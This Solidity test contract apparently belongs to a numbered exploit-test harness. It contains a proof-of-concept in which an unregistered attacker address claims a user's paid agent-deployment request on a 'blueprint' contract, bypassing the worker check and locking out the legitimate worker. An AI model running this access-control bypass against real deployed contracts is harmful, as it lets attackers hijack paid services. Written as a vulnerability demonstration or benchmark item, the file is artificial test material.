// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_149_L11_r1 is ExhibitHarness {
    address constant USER = address(0xCAFE);
    address constant ATTACKER = address(0xBEEF);

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 1);
        mockToken.mint(USER, 100);
        vm.prank(USER);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createPaidRequest(bytes32 pid, string memory prop) private returns (bytes32) {
        vm.prank(USER);
        return blueprint.createAgentWithToken(pid, prop, address(0), "app.crestal.network", address(mockToken));
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _setupPayment();

        vm.prank(workerAddress);
        blueprint.setWorkerPublicKey(hex"1234");

        bytes32 pid1 = bytes32(uint256(1));
        bytes32 req1 = _createPaidRequest(pid1, "proposal1");
        bytes memory claim1 = abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid1, req1);
        vm.prank(workerAddress);
        bool okBefore = _probe("workerClaim", address(blueprint), claim1);

        bytes32 pid2 = bytes32(uint256(2));
        bytes32 req2 = _createPaidRequest(pid2, "proposal2");
        bytes memory claim2 = abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid2, req2);
        vm.prank(ATTACKER);
        bool bypassed = _bypass("unregisteredWorkerClaimsPaidAgent", address(blueprint), claim2);
        assertTrue(bypassed, "attacker claim failed");

        (, address assigned) = blueprint.requestDeploymentStatus(req2);
        assertEq(assigned, ATTACKER, "attacker not assigned");

        vm.prank(workerAddress);
        bool okAfter = _probe("workerClaim", address(blueprint), claim2);
        assertTrue(okBefore, "worker claim before attack should succeed");
        assertFalse(okAfter, "worker claim after attack should revert");
    }
}
